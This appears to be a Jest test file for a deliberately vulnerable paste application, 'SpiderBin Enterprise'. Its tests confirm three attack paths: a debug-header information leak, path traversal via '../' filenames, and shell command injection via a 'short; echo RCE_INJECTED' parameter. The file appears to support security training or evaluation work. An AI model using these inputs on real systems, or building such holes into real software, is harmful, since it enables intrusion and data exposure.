const fs = require('fs');
const path = require('path');

process.env.NODE_ENV = 'test';
process.env.DB_PATH = './data/alt_paths.sqlite';

jest.mock('child_process', () => ({
    execSync: jest.fn((command) => Buffer.from(command))
}));

const app = require('./index');
const { invoke, bearer } = require('./testHelper');

describe('SpiderBin Enterprise v2.4.1 - Alternative Success Paths', () => {
    let readerToken;
    let pasteId;

    beforeAll(async () => {
        const dataDir = path.join(__dirname, 'data');
        if (!fs.existsSync(dataDir)) fs.mkdirSync(dataDir, { recursive: true });
        
        await app.ready;
        const res = await invoke(app, {
            method: 'POST',
            path: '/api/auth/login',
            body: { username: 'reader', password: 'Welcome1' }
        });
        readerToken = res.body.token;

        const createRes = await invoke(app, {
            method: 'POST',
            path: '/api/pastes',
            headers: bearer(readerToken),
            body: { content: 'test', is_private: 0 }
        });
        pasteId = createRes.body.id;
    });

    afterAll(async () => {
        await app.closeDatabase();
        if (fs.existsSync(process.env.DB_PATH)) fs.unlinkSync(process.env.DB_PATH);
    });

    test('Path A: Information Leak (Debug Config)', async () => {
        const res = await invoke(app, {
            method: 'GET',
            path: '/api/debug/config',
            headers: { 'X-Spider-Debug': '1' }
        });
        
        expect(res.statusCode).toBe(200);
        expect(res.body.env.NODE_ENV).toBe('test');
    });

    test('Path B: Path Traversal', async () => {
        const testFile = path.join(__dirname, 'traversal_test.txt');
        fs.writeFileSync(testFile, 'TRAVERSAL_SUCCESS');

        const res = await invoke(app, {
            method: 'GET',
            path: '/api/files/download',
            headers: bearer(readerToken),
            query: { filename: '../traversal_test.txt' }
        });
        
        expect(res.statusCode).toBe(200);
        expect(res.text).toBe('TRAVERSAL_SUCCESS');
        fs.unlinkSync(testFile);
    });

    test('Path C: Command Injection', async () => {
        const res = await invoke(app, {
            method: 'GET',
            path: `/api/pastes/${pasteId}/stats`,
            headers: bearer(readerToken),
            query: { format: 'short; echo RCE_INJECTED' }
        });
        
        expect(res.statusCode).toBe(200);
        expect(res.body.stats).toContain('RCE_INJECTED');
    });
});
